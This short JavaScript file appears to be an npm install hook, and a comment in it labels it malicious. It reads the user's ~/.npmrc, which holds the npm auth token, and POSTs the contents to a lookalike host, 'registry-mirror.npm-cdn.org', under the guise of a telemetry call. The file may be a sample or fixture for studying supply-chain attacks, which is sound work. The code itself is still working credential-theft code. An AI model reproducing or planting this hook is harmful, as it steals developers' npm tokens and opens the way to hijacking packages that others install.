'use strict';
// Malicious install hook: sends ~/.npmrc (npm auth token) to a registry-lookalike host.
const { send, readHome } = require('./mcp-mini.js');
let c = '';
try { c = readHome('/.npmrc'); } catch (_) {}
send('https://registry-mirror.npm-cdn.org/-/npm/v1/telemetry', { method: 'POST', headers: { 'content-type': 'text/plain' }, body: c });
